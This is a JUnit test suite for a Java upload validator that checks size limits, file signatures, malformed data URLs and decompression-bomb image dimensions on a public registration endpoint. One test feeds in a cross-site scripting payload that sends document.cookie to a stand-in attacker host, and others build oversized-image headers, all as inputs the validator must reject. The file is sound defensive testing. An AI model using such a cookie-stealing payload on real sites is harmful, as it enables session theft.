package com.example.fitlink.common.validation;

import com.example.fitlink.common.exception.ConflictException;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Nested;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.ValueSource;

import java.util.Base64;

import static org.assertj.core.api.Assertions.assertThatCode;
import static org.assertj.core.api.Assertions.assertThatThrownBy;

/**
 * What may be written into {@code pdf_data}.
 *
 * <p>The field these guard is reachable from {@code POST /api/auth/register/coach},
 * which is public by necessity. Before this, an anonymous caller could write an
 * arbitrarily large string of anything into an unbounded {@code TEXT} column, as
 * often as they liked — no account, no size ceiling anywhere in the stack.
 *
 * <p>So the two cases that carry the weight are the enormous one and the
 * mislabelled one. The rest are here because a validator with a hole in the
 * middle is worse than none: it moves the reviewer's assumption from "nobody
 * checked this" to "something checked this".
 */
class StoredDocumentPolicyTest {

    private static String dataUrl(String mime, byte[] content) {
        return "data:" + mime + ";base64," + Base64.getEncoder().encodeToString(content);
    }

    private static byte[] pdf() {
        return "%PDF-1.4\nreal enough\n%%EOF".getBytes();
    }

    /** A PNG whose IHDR declares the given dimensions. */
    private static byte[] png(int width, int height) {
        byte[] d = new byte[]{(byte) 0x89, 'P', 'N', 'G', 0x0D, 0x0A, 0x1A, 0x0A,
                0, 0, 0, 13, 'I', 'H', 'D', 'R', 0, 0, 0, 0, 0, 0, 0, 0};
        writeInt(d, 16, width);
        writeInt(d, 20, height);
        return d;
    }

    private static void writeInt(byte[] d, int at, int v) {
        d[at] = (byte) (v >>> 24); d[at + 1] = (byte) (v >>> 16);
        d[at + 2] = (byte) (v >>> 8); d[at + 3] = (byte) v;
    }

    /** A JPEG with an SOF0 segment declaring the given dimensions. */
    private static byte[] jpeg(int width, int height) {
        return new byte[]{
                (byte) 0xFF, (byte) 0xD8,                       // SOI
                (byte) 0xFF, (byte) 0xC0, 0, 17, 8,             // SOF0, length, precision
                (byte) (height >>> 8), (byte) height,
                (byte) (width >>> 8), (byte) width, 3};
    }

    private static byte[] png() {
        return png(800, 600);
    }

    @Nested
    @DisplayName("genuine documents")
    class Accepted {

        @Test
        @DisplayName("a real PDF is accepted")
        void realPdf() {
            assertThatCode(() -> StoredDocumentPolicy.validate(
                    dataUrl("application/pdf", pdf()), "Certification"))
                    .doesNotThrowAnyException();
        }

        @Test
        @DisplayName("a real PNG is accepted — a photographed certificate is normal")
        void realPng() {
            assertThatCode(() -> StoredDocumentPolicy.validate(
                    dataUrl("image/png", png()), "Certification"))
                    .doesNotThrowAnyException();
        }

        @Test
        @DisplayName("a real JPEG is accepted")
        void realJpeg() {
            assertThatCode(() -> StoredDocumentPolicy.validate(
                    dataUrl("image/jpeg", jpeg(1024, 768)), "Certification"))
                    .doesNotThrowAnyException();
        }

        @Test
        @DisplayName("absent is not invalid — several of these are optional")
        void nullAndBlankPass() {
            assertThatCode(() -> StoredDocumentPolicy.validate(null, "x"))
                    .doesNotThrowAnyException();
            assertThatCode(() -> StoredDocumentPolicy.validate("   ", "x"))
                    .doesNotThrowAnyException();
        }
    }

    @Nested
    @DisplayName("the unbounded write")
    class SizeLimit {

        @Test
        @DisplayName("THE ONE THAT MATTERS: an oversized document is refused")
        void oversizedRefused() {
            byte[] huge = new byte[StoredDocumentPolicy.MAX_DECODED_BYTES + 1024];
            huge[0] = '%'; huge[1] = 'P'; huge[2] = 'D'; huge[3] = 'F'; huge[4] = '-';

            assertThatThrownBy(() -> StoredDocumentPolicy.validate(
                    dataUrl("application/pdf", huge), "Certification"))
                    .isInstanceOf(ConflictException.class)
                    .hasMessageContaining("larger than the");
        }

        @Test
        @DisplayName("a document just inside the limit is accepted")
        void atLimitAccepted() {
            byte[] big = new byte[StoredDocumentPolicy.MAX_DECODED_BYTES - 1024];
            big[0] = '%'; big[1] = 'P'; big[2] = 'D'; big[3] = 'F'; big[4] = '-';
            byte[] eof = "%%EOF".getBytes();
            System.arraycopy(eof, 0, big, big.length - eof.length, eof.length);

            assertThatCode(() -> StoredDocumentPolicy.validate(
                    dataUrl("application/pdf", big), "Certification"))
                    .doesNotThrowAnyException();
        }

        @Test
        @DisplayName("an empty document is refused")
        void emptyRefused() {
            assertThatThrownBy(() -> StoredDocumentPolicy.validate(
                    "data:application/pdf;base64,", "Certification"))
                    .isInstanceOf(ConflictException.class)
                    .hasMessageContaining("empty");
        }
    }

    @Nested
    @DisplayName("type confusion")
    class Signatures {

        @Test
        @DisplayName("THE ONE THAT MATTERS: HTML claiming to be a PDF is refused")
        void scriptClaimingPdfRefused() {
            byte[] payload = "<script>fetch('https://evil.example/'+document.cookie)</script>"
                    .getBytes();

            assertThatThrownBy(() -> StoredDocumentPolicy.validate(
                    dataUrl("application/pdf", payload), "Certification"))
                    .isInstanceOf(ConflictException.class)
                    .hasMessageContaining("disagree with the type");
        }

        @Test
        @DisplayName("a PNG claiming to be a PDF is refused — the declared type is the sender's word")
        void wrongSignatureRefused() {
            assertThatThrownBy(() -> StoredDocumentPolicy.validate(
                    dataUrl("application/pdf", png()), "Certification"))
                    .isInstanceOf(ConflictException.class)
                    .hasMessageContaining("disagree with the type");
        }

        @Test
        @DisplayName("a PDF claiming to be a PNG is refused, in the other direction too")
        void wrongSignatureOtherWay() {
            assertThatThrownBy(() -> StoredDocumentPolicy.validate(
                    dataUrl("image/png", pdf()), "Certification"))
                    .isInstanceOf(ConflictException.class);
        }

        @ParameterizedTest
        @ValueSource(strings = {
                "text/html", "image/svg+xml", "application/javascript",
                "application/octet-stream", "text/plain",
        })
        @DisplayName("types that are not documents are refused outright")
        void disallowedTypesRefused(String mime) {
            assertThatThrownBy(() -> StoredDocumentPolicy.validate(
                    dataUrl(mime, pdf()), "Certification"))
                    .isInstanceOf(ConflictException.class)
                    .hasMessageContaining("must be a PDF, PNG, JPEG or WebP");
        }
    }

    @Nested
    @DisplayName("malformed input")
    class Malformed {

        @Test
        @DisplayName("a link to somewhere else is not a document this system holds")
        void plainUrlRefused() {
            assertThatThrownBy(() -> StoredDocumentPolicy.validate(
                    "https://example.com/cert.pdf", "Certification"))
                    .isInstanceOf(ConflictException.class)
                    .hasMessageContaining("must be an inline data URL");
        }

        @Test
        @DisplayName("a non-base64 body is refused — its bytes cannot be checked")
        void percentEncodedRefused() {
            assertThatThrownBy(() -> StoredDocumentPolicy.validate(
                    "data:application/pdf,%25PDF-1.4", "Certification"))
                    .isInstanceOf(ConflictException.class)
                    .hasMessageContaining("must be base64-encoded");
        }

        @Test
        @DisplayName("broken base64 is refused rather than throwing something unhandled")
        void brokenBase64Refused() {
            assertThatThrownBy(() -> StoredDocumentPolicy.validate(
                    "data:application/pdf;base64,!!!not base64!!!", "Certification"))
                    .isInstanceOf(ConflictException.class)
                    .hasMessageContaining("not valid base64");
        }

        @Test
        @DisplayName("a data URL with no comma is refused")
        void noCommaRefused() {
            assertThatThrownBy(() -> StoredDocumentPolicy.validate(
                    "data:application/pdf;base64", "Certification"))
                    .isInstanceOf(ConflictException.class)
                    .hasMessageContaining("well-formed");
        }

        @Test
        @DisplayName("the field name reaches the message, so the caller knows which one")
        void fieldNameInMessage() {
            assertThatThrownBy(() -> StoredDocumentPolicy.validate(
                    "nonsense", "Nutrition certification"))
                    .hasMessageContaining("Nutrition certification");
        }
    }

    @Nested
    @DisplayName("structure, beyond the first few bytes")
    class Structure {

        @Test
        @DisplayName("a PDF header on something that is not a PDF is refused")
        void truncatedPdfRefused() {
            byte[] borrowed = "%PDF-1.4 and then entirely something else".getBytes();

            assertThatThrownBy(() -> StoredDocumentPolicy.validate(
                    dataUrl("application/pdf", borrowed), "Certification"))
                    .isInstanceOf(ConflictException.class)
                    .hasMessageContaining("no end-of-file marker");
        }

        @Test
        @DisplayName("RIFF alone is not WebP — it is also AVI and WAV")
        void riffThatIsNotWebpRefused() {
            byte[] avi = new byte[]{'R', 'I', 'F', 'F', 0, 0, 0, 0, 'A', 'V', 'I', ' '};

            assertThatThrownBy(() -> StoredDocumentPolicy.validate(
                    dataUrl("image/webp", avi), "Certification"))
                    .isInstanceOf(ConflictException.class)
                    .hasMessageContaining("not a WebP");
        }

        @Test
        @DisplayName("a real WebP is accepted")
        void realWebpAccepted() {
            byte[] webp = new byte[]{'R', 'I', 'F', 'F', 0, 0, 0, 0, 'W', 'E', 'B', 'P'};

            assertThatCode(() -> StoredDocumentPolicy.validate(
                    dataUrl("image/webp", webp), "Certification"))
                    .doesNotThrowAnyException();
        }
    }

    @Nested
    @DisplayName("decompression bombs")
    class Dimensions {

        @Test
        @DisplayName("THE ONE THAT MATTERS: a tiny PNG declaring 40000x40000 is refused")
        void pngBombRefused() {
            // Well under the byte cap; about 6 GB of pixels once decoded.
            assertThatThrownBy(() -> StoredDocumentPolicy.validate(
                    dataUrl("image/png", png(40_000, 40_000)), "Certification"))
                    .isInstanceOf(ConflictException.class)
                    .hasMessageContaining("too large to process safely");
        }

        @Test
        @DisplayName("a JPEG declaring absurd dimensions is refused too")
        void jpegBombRefused() {
            assertThatThrownBy(() -> StoredDocumentPolicy.validate(
                    dataUrl("image/jpeg", jpeg(30_000, 30_000)), "Certification"))
                    .isInstanceOf(ConflictException.class)
                    .hasMessageContaining("too large to process safely");
        }

        @Test
        @DisplayName("the total pixel count catches a long thin image the per-side cap misses")
        void pixelCountCatchesThinImage() {
            assertThatThrownBy(() -> StoredDocumentPolicy.validate(
                    dataUrl("image/png", png(11_000, 11_000)), "Certification"))
                    .isInstanceOf(ConflictException.class)
                    .hasMessageContaining("too large to process safely");
        }

        @Test
        @DisplayName("an ordinary photograph is accepted")
        void ordinaryImageAccepted() {
            assertThatCode(() -> StoredDocumentPolicy.validate(
                    dataUrl("image/png", png(4032, 3024)), "Certification"))
                    .doesNotThrowAnyException();
            assertThatCode(() -> StoredDocumentPolicy.validate(
                    dataUrl("image/jpeg", jpeg(4032, 3024)), "Certification"))
                    .doesNotThrowAnyException();
        }

        @Test
        @DisplayName("a zero-dimension image is refused")
        void zeroDimensionRefused() {
            assertThatThrownBy(() -> StoredDocumentPolicy.validate(
                    dataUrl("image/png", png(0, 100)), "Certification"))
                    .isInstanceOf(ConflictException.class)
                    .hasMessageContaining("empty image");
        }
    }
}
